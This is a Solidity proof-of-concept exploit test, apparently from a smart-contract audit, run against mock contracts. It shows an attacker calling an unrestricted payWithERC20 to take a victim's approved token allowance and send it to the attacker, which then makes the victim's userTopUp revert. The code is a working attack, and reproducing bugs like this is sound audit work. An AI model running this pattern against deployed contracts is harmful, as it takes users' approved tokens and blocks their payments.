// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9111_L00_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // The report's exact mechanism (EIP-2612 permit nonce consumption) is not
        // reachable: MockERC20 has no permit() and payWithERC20 never calls permit().
        // The equivalent front-running griefing available in this code is that
        // payWithERC20 is unrestricted, so an attacker can pre-empt a victim's
        // payment transaction by consuming the victim's one-time allowance, making
        // the victim's userTopUp revert.
        blueprint.addPaymentAddress(address(mockToken));

        address victim1 = address(0xBEEF1);
        address victim2 = address(0xBEEF2);
        address attacker = address(0xCAFE);
        uint256 amount = 100e18;

        mockToken.mint(victim1, amount);
        mockToken.mint(victim2, amount);

        // Normal setup: each victim approves the protocol to charge fees.
        vm.prank(victim1);
        mockToken.approve(address(blueprint), amount);
        vm.prank(victim2);
        mockToken.approve(address(blueprint), amount);

        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes memory data =
            abi.encodeWithSelector(BlueprintCore.userTopUp.selector, address(mockToken), amount);

        // Probe before: a legitimate userTopUp succeeds.
        vm.prank(victim1);
        (bool okBefore,) = _probe("userTopUp", address(blueprint), data);
        assertTrue(okBefore, "legit userTopUp should succeed before attack");

        // Attacker front-runs victim2's pending userTopUp by consuming the victim's
        // one-time allowance through the unrestricted payWithERC20.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim2, attacker);

        // Probe after: a fresh legitimate userTopUp from victim2 now reverts.
        vm.prank(victim2);
        (bool okAfter,) = _probe("userTopUp", address(blueprint), data);
        assertFalse(okAfter, "victim2 userTopUp should be blocked after front-run");
    }
}

